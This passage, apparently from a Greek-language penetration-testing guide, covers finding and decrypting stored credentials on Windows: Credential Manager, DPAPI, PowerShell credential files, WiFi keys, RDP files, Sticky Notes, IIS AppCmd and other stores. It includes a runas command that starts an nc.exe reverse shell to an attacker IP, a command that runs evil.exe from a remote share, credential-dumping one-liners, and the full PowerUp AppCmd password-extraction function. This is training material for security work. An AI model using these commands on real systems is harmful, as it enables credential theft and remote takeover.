Αν οι εφαρμογές δεν αλληλεπιδρούν με τη Διαχείριση διαπιστευτηρίων, δεν νομίζω ότι μπορούν να χρησιμοποιήσουν τα διαπιστευτήρια για έναν συγκεκριμένο πόρο. Επομένως, αν η εφαρμογή σας θέλει να χρησιμοποιήσει το θησαυροφυλάκιο, θα πρέπει με κάποιον τρόπο να **επικοινωνήσει με τη Διαχείριση διαπιστευτηρίων και να ζητήσει τα διαπιστευτήρια για αυτόν τον πόρο** από το προεπιλεγμένο θησαυροφυλάκιο αποθήκευσης.

Χρησιμοποιήστε το `cmdkey` για να εμφανίσετε τα αποθηκευμένα διαπιστευτήρια στον υπολογιστή.

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

Στη συνέχεια, μπορείτε να χρησιμοποιήσετε το `runas` με την επιλογή `/savecred` για να χρησιμοποιήσετε τα αποθηκευμένα διαπιστευτήρια. Το ακόλουθο παράδειγμα καλεί ένα απομακρυσμένο εκτελέσιμο αρχείο μέσω κοινόχρηστου στοιχείου SMB.

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

Χρήση του `runas` με ένα παρεχόμενο σύνολο διαπιστευτηρίων.

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

Σημειώστε ότι τα mimikatz, lazagne, [credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html), [VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html), ή από τη [μονάδα Powershells του Empire](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1).

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>UWP PasswordVault / Θυρίδα διαπιστευτηρίων

Οι σύγχρονες εφαρμογές UWP των Windows, το Microsoft Edge και οι σύγχρονες υπηρεσίες συστήματος αποθηκεύουν διακριτικά ελέγχου ταυτότητας και κωδικούς πρόσβασης σε απλό κείμενο μέσα στο `PasswordVault` της Universal Windows Platform (UWP) (που εμφανίζεται επίσης ως `Web Credentials` στο `vaultcmd`). Αυτός ο χώρος αποθήκευσης είναι απομονωμένος ανά περίοδο λειτουργίας και μπορεί να αποκρυπτογραφηθεί εγγενώς χωρίς δικαιώματα διαχειριστή ή `SeDebugPrivilege`.

Εκτελέστε αυτήν την εντολή PowerShell μέσα στην ενεργή περίοδο λειτουργίας του χρήστη, για να εξαγάγετε και να αποκρυπτογραφήσετε αμέσως όλα τα αποθηκευμένα ονόματα χρηστών και τους κωδικούς πρόσβασης σε απλό κείμενο:

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

Το **Data Protection API (DPAPI)** παρέχει μια μέθοδο συμμετρικής κρυπτογράφησης δεδομένων και χρησιμοποιείται κυρίως στο λειτουργικό σύστημα Windows για τη συμμετρική κρυπτογράφηση ασύμμετρων ιδιωτικών κλειδιών. Η κρυπτογράφηση αυτή αξιοποιεί ένα μυστικό χρήστη ή συστήματος, το οποίο συμβάλλει σημαντικά στην εντροπία.

Το **DPAPI επιτρέπει την κρυπτογράφηση κλειδιών μέσω ενός συμμετρικού κλειδιού που προκύπτει από τα στοιχεία σύνδεσης του χρήστη**. Σε περιπτώσεις κρυπτογράφησης συστήματος, χρησιμοποιεί τα μυστικά ελέγχου ταυτότητας τομέα του συστήματος.

Τα κρυπτογραφημένα RSA κλειδιά χρήστη, μέσω του DPAPI, αποθηκεύονται στον κατάλογο `%APPDATA%\Microsoft\Protect\{SID}`, όπου το `{SID}` αντιστοιχεί στο [αναγνωριστικό ασφαλείας](https://en.wikipedia.org/wiki/Security_Identifier) του χρήστη. Το **κλειδί DPAPI, το οποίο βρίσκεται μαζί με το κύριο κλειδί που προστατεύει τα ιδιωτικά κλειδιά του χρήστη στο ίδιο αρχείο**, αποτελείται συνήθως από 64 byte τυχαίων δεδομένων. (Σημειώστε ότι η πρόσβαση σε αυτόν τον κατάλογο είναι περιορισμένη, με αποτέλεσμα να μην είναι δυνατή η εμφάνιση των περιεχομένων του με την εντολή `dir` στο CMD, αν και μπορούν να εμφανιστούν μέσω PowerShell).

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

Μπορείτε να χρησιμοποιήσετε τη **μονάδα mimikatz** `dpapi::masterkey` με τα κατάλληλα ορίσματα (`/pvk` ή `/rpc`) για να το αποκρυπτογραφήσετε.

Τα **αρχεία διαπιστευτηρίων που προστατεύονται από τον κύριο κωδικό πρόσβασης** βρίσκονται συνήθως στη θέση:

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

Μπορείτε να χρησιμοποιήσετε τη **μονάδα mimikatz** `dpapi::cred` με το κατάλληλο `/masterkey` για να το αποκρυπτογραφήσετε.\
Μπορείτε να **εξαγάγετε πολλά DPAPI** **κύρια κλειδιά** από τη **μνήμη** με τη μονάδα `sekurlsa::dpapi` (αν είστε root).


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>Διαπιστευτήρια PowerShell

Τα **διαπιστευτήρια PowerShell** χρησιμοποιούνται συχνά για **δέσμες ενεργειών** και εργασίες αυτοματοποίησης, ως ένας βολικός τρόπος αποθήκευσης κρυπτογραφημένων διαπιστευτηρίων. Τα διαπιστευτήρια προστατεύονται με **DPAPI**, πράγμα που συνήθως σημαίνει ότι μπορούν να αποκρυπτογραφηθούν μόνο από τον ίδιο χρήστη στον ίδιο υπολογιστή όπου δημιουργήθηκαν.

Ένα εξαγόμενο διαπιστευτήριο μπορεί να έχει αυθαίρετο όνομα αρχείου ή διαδρομή `.xml`. Όταν μια δέσμη ενεργειών ή η απογραφή αρχείων υποδεικνύει ένα τέτοιο αρχείο, εντοπίστε τον πραγματικό κατάλογο προφίλ του λογαριασμού αντί να υποθέσετε ότι βρίσκεται στο `C:\Users`: [Τα Windows μπορούν να τοποθετήσουν τα προφίλ αλλού](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory). Ένα αναγνώσιμο αρχείο αποτελεί μόνο ένδειξη· τα [Windows δεσμεύουν ένα κρυπτογραφημένο διαπιστευτήριο στον χρήστη και τον υπολογιστή που το εξήγαγαν μέσω του `Export-Clixml`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml), και οποιοσδήποτε ανακτημένος λογαριασμός πρέπει ξεχωριστά να διαθέτει έγκυρα δικαιώματα στην προβλεπόμενη υπηρεσία. Ελέγξτε πρώτα τις διαδρομές και τις ACL, χωρίς να εμφανίζετε κρυπτογραφημένες ή απλού κειμένου τιμές κατά τη συνήθη καταγραφή.

Για να **αποκρυπτογραφήσετε** διαπιστευτήρια PS από το αρχείο που τα περιέχει, μπορείτε να κάνετε τα εξής:

```bash
PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### WiFi

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>Αποθηκευμένες συνδέσεις RDP

Μπορείτε να τις βρείτε στο `HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
και στο `HKCU\Software\Microsoft\Terminal Server Client\Servers\`

### <span class="translation-source-anchor" id="recently-run-commands"></span>Εντολές που εκτελέστηκαν πρόσφατα

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**Διαχειριστής διαπιστευτηρίων Απομακρυσμένης επιφάνειας εργασίας**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

Χρησιμοποιήστε τη λειτουργική μονάδα `dpapi::rdg` του **Mimikatz** με το κατάλληλο `/masterkey` για να **αποκρυπτογραφήσετε αρχεία .rdg**\
Μπορείτε να **εξαγάγετε πολλά κύρια κλειδιά DPAPI** από τη μνήμη με τη λειτουργική μονάδα `sekurlsa::dpapi` του Mimikatz

**Το mRemoteNG χρησιμοποιεί διαφορετικό χώρο αποθήκευσης συνδέσεων.** Εξετάστε τα αναγνώσιμα αρχεία XML στον φάκελο `%APPDATA%\mRemoteNG` και στα Έγγραφα χρήστη, συμπεριλαμβανομένων αρχείων με συνηθισμένα ονόματα, όπως `config.xml`. Εντοπίστε το σχήμα σύνδεσης και τα κρυπτογραφημένα χαρακτηριστικά `Password` πριν θεωρήσετε ένα αρχείο XML πιθανό διαπιστευτήριο. Η αποθηκευμένη τιμή δεν είναι κωδικός πρόσβασης DPAPI/RDCMan· η ανάκτησή της εξαρτάται από τις ρυθμίσεις κρυπτογράφησης του αρχείου και από το αν χρησιμοποιήθηκε προσαρμοσμένος κύριος κωδικός πρόσβασης. Αποφύγετε την εκτύπωση κρυπτογραφημένων τιμών κατά την ευρεία αναζήτηση.

Οι **εξαγωγές προφίλ του Remote Desktop Plus** μπορεί επίσης να είναι αναγνώσιμες σε καταλόγους χρηστών ή σε κοινόχρηστο φάκελο διαχείρισης. Μια παλαιότερη εξαγωγή `profiles.xml` έχει καταχωρίσεις `Data/Profile` με στοιχεία `ProfileName`, `Password` και `Secure`. Αντιμετωπίστε ένα μη κενό στοιχείο κωδικού πρόσβασης ως πιθανό διαπιστευτήριο, χωρίς να το εκτυπώσετε ή να υποθέσετε ότι είναι απλό κείμενο: [ο προμηθευτής αναφέρει](https://www.donkz.nl/) ότι η προστασία προφίλ μπορεί να συνδέεται με τον λογαριασμό και τον υπολογιστή που τη δημιούργησαν ή να έχει ρυθμιστεί με λιγότερο αυστηρό τρόπο. Επιβεβαιώστε την προέλευση του αρχείου και τις προϋποθέσεις ανάκτησης πριν βασιστείτε σε αυτό.

### <span class="translation-source-anchor" id="sticky-notes"></span>Σημειώσεις Sticky Notes

Οι χρήστες συχνά χρησιμοποιούν την εφαρμογή Sticky Notes σε σταθμούς εργασίας Windows για να **αποθηκεύουν κωδικούς πρόσβασης** και άλλες πληροφορίες, χωρίς να συνειδητοποιούν ότι πρόκειται για αρχείο βάσης δεδομένων. Αυτό το αρχείο βρίσκεται στο `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` και αξίζει πάντα να το αναζητήσετε και να το εξετάσετε.

Οι χρήστες μερικές φορές αποθηκεύουν κωδικούς πρόσβασης και άλλες πληροφορίες σε εφαρμογές αυτοκόλλητων σημειώσεων. Η εφαρμογή Sticky Notes της Microsoft που διανέμεται ως πακέτο αποθηκεύει συνήθως τις σημειώσεις στο `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`· παλαιότερες ή διαφορετικές εφαρμογές μπορεί να χρησιμοποιούν άλλους χώρους αποθήκευσης στο προφίλ χρήστη, συμπεριλαμβανομένου του LevelDB. Προσδιορίστε την εγκατεστημένη εφαρμογή και τη μορφή αποθήκευσης προτού θεωρήσετε ότι η απουσία αρχείου SQLite σημαίνει πως δεν υπάρχουν σημειώσεις.

Αν το Sticky Notes χρησιμοποιεί καταγραφή προεγγραφής SQLite, ένα αντίγραφο μόνο του `plum.sqlite` ενδέχεται να παραλείπει πρόσφατες σημειώσεις που έχουν ήδη καταχωριστεί. Διατηρήστε το αντίστοιχο `plum.sqlite-wal` μαζί με ένα συνεπές αντίγραφο της βάσης δεδομένων και συμπεριλάβετε το `plum.sqlite-shm`, αν είναι διαθέσιμο· ο δείκτης κοινόχρηστης μνήμης μπορεί να αναδημιουργηθεί, αλλά το WAL αποτελεί μέρος της μόνιμης κατάστασης της βάσης δεδομένων. Δείτε την [τεκμηρίωση WAL του SQLite](https://www.sqlite.org/wal.html). Μια σημείωση που περιέχει όνομα λογαριασμού ή κωδικό πρόσβασης αποτελεί μόνο ένδειξη για διαπιστευτήρια: επαληθεύστε ξεχωριστά τον λογαριασμό, τα επιτρεπόμενα δικαιώματα πρόσβασης και την επαναχρησιμοποίηση του κωδικού πρόσβασης. Μια κρυπτογραφημένη εγγραφή διαχειριστή κωδικών πρόσβασης απαιτεί επιπλέον το πραγματικό κλειδί αποκρυπτογράφησης και ερμηνεία ειδική για την εφαρμογή, προτού μπορέσει να τεκμηριώσει σύνδεση με υψηλότερα δικαιώματα.

### AppCmd.exe

**Σημειώστε ότι για την ανάκτηση κωδικών πρόσβασης από το AppCmd.exe πρέπει να είστε Administrator και να εκτελείτε το πρόγραμμα σε επίπεδο υψηλής ακεραιότητας.**\
Το **AppCmd.exe** βρίσκεται στον κατάλογο `%systemroot%\system32\inetsrv\`.\
Αν υπάρχει αυτό το αρχείο, είναι πιθανό να έχουν διαμορφωθεί ορισμένα **διαπιστευτήρια** και να μπορούν να **ανακτηθούν**.

Αυτός ο κώδικας εξήχθη από το [**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1):

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

Ελέγξτε αν υπάρχει το `C:\Windows\CCM\SCClient.exe`.\
Τα προγράμματα εγκατάστασης **εκτελούνται με δικαιώματα SYSTEM**, πολλά είναι ευάλωτα σε **DLL Sideloading (πληροφορίες από** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc)).

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="files-and-registry-credentials"></span>Αρχεία και μητρώο (διαπιστευτήρια)

### <span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>Τεχνουργήματα διαπιστευτηρίων στο μητρώο εργαλείων υποστήριξης

Ορισμένες παλαιότερες εγκαταστάσεις απομακρυσμένης υποστήριξης διατηρούν ονόματα τιμών σχετικών με κωδικούς πρόσβασης σε σταθερά κλειδιά μητρώου της εφαρμογής. Για παράδειγμα, το `SecurityPasswordAES` του TeamViewer προσδιόριζε έναν διαμορφωμένο στατικό κωδικό πρόσβασης συνεδρίας σε εκδόσεις πριν από την 9, σύμφωνα με την [εξήγηση του προμηθευτή για το κλειδί μητρώου](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988). Ένας δείκτης ονόματος τιμής αποτελεί μόνο αφορμή για έλεγχο: επαληθεύστε την εγκατεστημένη έκδοση, τα αναγνώσιμα δεδομένα της τιμής, τη μορφή και την τρέχουσα συμπεριφορά ελέγχου ταυτότητας προτού αξιολογήσετε το διαπιστευτήριο. Για τη μετάβαση από έναν κωδικό πρόσβασης απομακρυσμένης υποστήριξης σε έναν λογαριασμό Windows με περισσότερα δικαιώματα απαιτείται επιπλέον πραγματική επαναχρησιμοποίηση του κωδικού πρόσβασης και εξουσιοδότηση για τον συγκεκριμένο λογαριασμό. Μην συμπεριλαμβάνετε κρυπτοκείμενο και ανακτημένους κωδικούς πρόσβασης στα αποτελέσματα συνήθους απαρίθμησης.

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>Κοινόχρηστα υπολογιστικά φύλλα με προστατευμένα φύλλα

Αν υπάρχει η υποψία ότι ένα αναγνώσιμο κοινόχρηστο βιβλίο εργασίας περιέχει δεδομένα λογαριασμών, διακρίνετε την **κρυπτογράφηση αρχείου** από την προστασία φύλλου εργασίας ή τις κρυφές στήλες. Η [Microsoft αναφέρει](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel) ότι η προστασία φύλλου εργασίας ελέγχει την επεξεργασία και δεν αποτελεί χαρακτηριστικό ασφαλείας· από μόνη της δεν αποδεικνύει ότι τα περιεχόμενα του βιβλίου εργασίας είναι κρυπτογραφημένα. Ελέγχετε μόνο εξουσιοδοτημένα και σχετικά αρχεία και αποφύγετε την εκτύπωση πιθανών μυστικών κατά την ευρεία απαρίθμηση. Μια αναγνώσιμη διαδρομή `.xlsx`, ένα προστατευμένο φύλλο ή μια κρυφή στήλη από μόνα τους δεν αποδεικνύουν ότι υπάρχουν διαπιστευτήρια ή ότι κάποιος λογαριασμός έχει αυξημένα δικαιώματα· επαληθεύστε ξεχωριστά τα πραγματικά δεδομένα και τα τρέχοντα δικαιώματα του λογαριασμού.

### <span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>Αποθηκευμένα patches αλλαγών σε διακομιστή CI

Ένας διακομιστής CI μπορεί να διατηρεί υποβληθείσες αλλαγές πηγαίου κώδικα στον κατάλογο δεδομένων του ακόμη και μετά την ολοκλήρωση της διαδικασίας κατασκευής. Η [TeamCity τεκμηριώνει](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html) το `system/changes` ως χώρο αποθήκευσης αλλαγών για απομακρυσμένες εκτελέσεις· ο κατάλογος δεδομένων μπορεί να διαμορφωθεί και δεν βρίσκεται απαραίτητα στο `ProgramData`. Μια αναγνώσιμη ενημερωμένη έκδοση κώδικα μπορεί να διατηρεί αναφορές που έχουν αφαιρεθεί ή προστεθεί σε ένα αρχείο διαπιστευτηρίων, ένα κλειδί κρυπτογράφησης ή ένα σενάριο που χρησιμοποιεί και τα δύο. Για παράδειγμα, μια ροή εργασιών PowerShell `ConvertTo-SecureString -Key` χρειάζεται τόσο το κλειδί AES όσο και την κρυπτογραφημένη συμβολοσειρά· η [Microsoft τεκμηριώνει](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) ότι το κλειδί παρέχεται ξεχωριστά. Εξετάστε πρώτα μόνο τα ονόματα ενημερωμένων εκδόσεων κώδικα στα οποία έχετε πρόσβαση και, στη συνέχεια, ελέγξτε το σχετικό περιεχόμενο με την κατάλληλη εξουσιοδότηση, χωρίς να εμφανίζετε μυστικά κατά τη συνήθη απαρίθμηση. Μια διαδρομή ενημερωμένης έκδοσης κώδικα, μια κρυπτογραφημένη τιμή ή μια αναφορά κλειδιού από μόνη της δεν αποδεικνύει την ύπαρξη έγκυρων διαπιστευτηρίων ή πρόσβασης με υψηλότερα προνόμια. Περιορίστε τα ACL των καταλόγων δεδομένων και αποφύγετε την ενσωμάτωση μυστικών στις αλλαγές της διαδικασίας δημιουργίας.

### <span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>Προσαρμοσμένη εναλλαγή κωδικού πρόσβασης τοπικού διαχειριστή

Ένας αυτοσχέδιος μηχανισμός εναλλαγής κωδικών πρόσβασης μπορεί να αποθηκεύει έναν κρυπτογραφημένο κωδικό πρόσβασης τοπικού διαχειριστή σε μια τοπική υπηρεσία, διατηρώντας τα διαπιστευτήρια του χώρου αποθήκευσης δεδομένων σε ένα αναγνώσιμο αρχείο `.env` ή δίπλα στο εκτελέσιμο αρχείο ενημέρωσης. Εξετάστε από κοινού την προγραμματισμένη εργασία, τον λογαριασμό, τα ACL των ρυθμίσεων, τον ακροατή και τα δικαιώματα του χώρου αποθήκευσης δεδομένων της διαδικασίας ενημέρωσης. Ένας χώρος αποθήκευσης δεδομένων που είναι προσβάσιμος μόνο μέσω loopback εξακολουθεί να είναι προσβάσιμος σε έναν τοπικό χρήστη με έγκυρα διαπιστευτήρια, αλλά η αυθεντικοποίηση από μόνη της δεν αποδεικνύει ότι έχει δικαίωμα ανάγνωσης των σχετικών εγγραφών. Αν το seed κρυπτογράφησης ή το υλικό του κλειδιού είναι προσβάσιμο δίπλα στο κρυπτοκείμενο, εξετάστε την ακριβή παραγωγή του κλειδιού προτού εμπιστευτείτε την κρυπτογράφηση. Ένα σχήμα που παράγει ντετερμινιστικά ένα κλειδί AES από ένα εκτεθειμένο seed χρησιμοποιώντας το [`math/rand`](https://pkg.go.dev/math/rand) της Go είναι ακατάλληλο για την προστασία αυτού του κωδικού πρόσβασης· η Go τεκμηριώνει ότι αυτό το πακέτο δεν ενδείκνυται για τυχαιότητα ευαίσθητη ως προς την ασφάλεια. Πριν θεωρήσετε έναν κωδικό πρόσβασης που ανακτήθηκε ως οδό κλιμάκωσης προνομίων, επιβεβαιώστε ότι είναι ακόμη έγκυρος και ανήκει σε λογαριασμό της τοπικής ομάδας Administrators. Μια προγραμματισμένη εργασία, μια διαδρομή `.env` ή ένα κρυπτογραφημένο δυαδικό αντικείμενο από μόνα τους δεν αποδεικνύουν καμία από αυτές τις προϋποθέσεις. Μην εμφανίζετε κωδικούς πρόσβασης και υλικό κλειδιών κατά τη συνήθη απαρίθμηση.

Χρησιμοποιήστε το [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview) για τη διαχείριση κωδικών πρόσβασης τοπικών διαχειριστών. Τα στοιχεία ελέγχου πρόσβασης και η αποθήκευσή τους σε κατάλογο ή σε υποδομή Entra διαφέρουν από εκείνα ενός προσαρμοσμένου τοπικού χώρου αποθήκευσης δεδομένων· οι [ρόλοι του Elasticsearch](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/) καθορίζουν επίσης αν ένας αυθεντικοποιημένος χρήστης του χώρου αποθήκευσης δεδομένων μπορεί να διαβάσει συγκεκριμένο ευρετήριο.

### <span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Αρχεία προσθέτων διακομιστή Java και επαναχρησιμοποίηση διαπιστευτηρίων

Ορισμένα πρόσθετα διακομιστή Java διανέμονται ως αρχεία JAR στον κατάλογο `plugins` ενός διακομιστή. Ένα προσαρμοσμένο πρόσθετο που είναι αναγνώσιμο ενδέχεται να περιέχει ρυθμίσεις ή bytecode με ενσωματωμένα διαπιστευτήρια υπηρεσίας. Εξετάστε το αρχείο μόνο εφόσον έχετε εξουσιοδότηση και μην εμφανίζετε μυστικά που ανακτήθηκαν κατά τη συνήθη απαρίθμηση. Μια διαδρομή προσθέτου από μόνη της δεν αποδεικνύει ότι υπάρχει μυστικό, ενώ ένας κωδικός πρόσβασης υπηρεσίας που ανακτήθηκε οδηγεί σε υψηλότερα προνόμια μόνο αν είναι επίσης έγκυρος για λογαριασμό με περισσότερα προνόμια. Ελέγξτε τα ACL των σχετικών αρχείων και αντικαταστήστε τα επαναχρησιμοποιημένα διαπιστευτήρια με ξεχωριστά μυστικά. Δείτε τον [οδηγό εγκατάστασης προσθέτων του PaperMC](https://docs.papermc.io/paper/adding-plugins/) για τη διάταξη των καταλόγων και την [τεκμηρίωση JAR της Oracle](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html) για τα περιεχόμενα των αρχείων.

### <span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Διαπιστευτήρια ενσωματωμένης βάσης δεδομένων Openfire

Μια εγκατάσταση του Openfire που χρησιμοποιεί την ενσωματωμένη βάση δεδομένων του μπορεί να διατηρεί το `openfire.script` στο `Openfire\embedded-db`. Αν ο τρέχων λογαριασμός μπορεί να το διαβάσει, εξετάστε μαζί τις εγγραφές `OFUSER` και την ιδιότητα `passwordKey`. Η [τεκμηρίωση παρόχων χρηστών](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html) του Openfire αναφέρει ότι οι κωδικοί πρόσβασης μπορούν να αποθηκεύονται ως απλό κείμενο ή να κρυπτογραφούνται με κλειδί που διατηρείται σε αυτή την ιδιότητα. Ένας κωδικός πρόσβασης που ανακτήθηκε έχει σημασία για την κλιμάκωση προνομίων μόνο αν εξακολουθεί να είναι έγκυρος για μια ταυτότητα με περισσότερα προνόμια· το όνομα του αρχείου από μόνο του δεν αποδεικνύει ούτε πρόσβαση ανάγνωσης ούτε επαναχρησιμοποίηση διαπιστευτηρίων. Η διαδρομή αποτελεί ένδειξη για την απογραφή, γι’ αυτό μην συμπεριλαμβάνετε περιεχόμενο βάσης δεδομένων και διαπιστευτήρια στα συνήθη αποτελέσματα απαρίθμησης.

Το ξεχωριστό αρχείο `Openfire\conf\openfire.xml` μπορεί να αποκαλύψει τις διαμορφωμένες θύρες της κονσόλας διαχείρισης και τη διεπαφή στην οποία δεσμεύεται, ακόμη και όταν χρησιμοποιείται εξωτερική βάση δεδομένων. Το Openfire συνήθως δεσμεύει την κονσόλα διαχείρισης στη διεύθυνση loopback· ωστόσο, ένας τοπικός λογαριασμός μπορεί να προσπελάσει αυτή τη διεύθυνση αν ο ακροατής είναι ενεργός. Ελέγξτε μαζί τον πραγματικό ακροατή, τον εξουσιοδοτημένο ρόλο διαχειριστή, την πολιτική μεταφόρτωσης προσθέτων και την ταυτότητα της υπηρεσίας Openfire. Ένας διαχειριστής που μπορεί να εγκαταστήσει ένα πρόσθετο ενδέχεται να προκαλέσει την εκτέλεση του κώδικα του προσθέτου στο πλαίσιο της υπηρεσίας, η οποία μπορεί να διαθέτει υψηλά προνόμια όταν η υπηρεσία εκτελείται ως LocalSystem. Ένας ίδιος κωδικός πρόσβασης λογαριασμού ή μια αναγνώσιμη διαδρομή διαμόρφωσης από μόνα τους δεν αποδεικνύουν πρόσβαση στην κονσόλα διαχείρισης ή εκτέλεση κώδικα. Δείτε τον [οδηγό εγκατάστασης και διαχείρισης προσθέτων](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html) του προμηθευτή και την [ιδιότητα API μεταφόρτωσης προσθέτων](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html).

### <span class="translation-source-anchor" id="forensic-management-server-configuration"></span>Διαμόρφωση διακομιστή διαχείρισης για εγκληματολογική εξέταση

